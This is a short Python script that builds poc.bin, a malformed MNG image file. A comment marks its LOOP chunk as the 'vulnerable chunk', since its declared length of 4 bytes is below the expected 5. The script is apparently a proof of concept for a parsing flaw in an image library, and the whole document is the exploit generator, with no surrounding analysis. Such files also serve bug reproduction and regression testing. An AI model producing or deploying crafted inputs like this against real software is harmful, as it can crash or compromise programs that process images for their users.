#!/usr/bin/env python3
import struct
import zlib


def chunk(ctype: bytes, data: bytes) -> bytes:
    crc = zlib.crc32(ctype + data) & 0xFFFFFFFF
    return struct.pack(">I", len(data)) + ctype + data + struct.pack(">I", crc)


out = bytearray()

# MNG signature
out += b"\x8aMNG\r\n\x1a\n"

# MHDR payload: width, height, ticks/sec, layers, frames (5 x uint32 = 20 bytes)
mhdr = struct.pack(">I", 1) + struct.pack(">I", 1) + struct.pack(">I", 1) + \
       struct.pack(">I", 1) + struct.pack(">I", 1)
out += chunk(b"MHDR", mhdr)

# Vulnerable chunk: type LOOP, declared length 4 (< 5), data "LOOP"
out += chunk(b"LOOP", b"LOOP")

# IEND terminator
out += chunk(b"IEND", b"")

with open("poc.bin", "wb") as f:
    f.write(out)

print("wrote poc.bin", len(out), "bytes")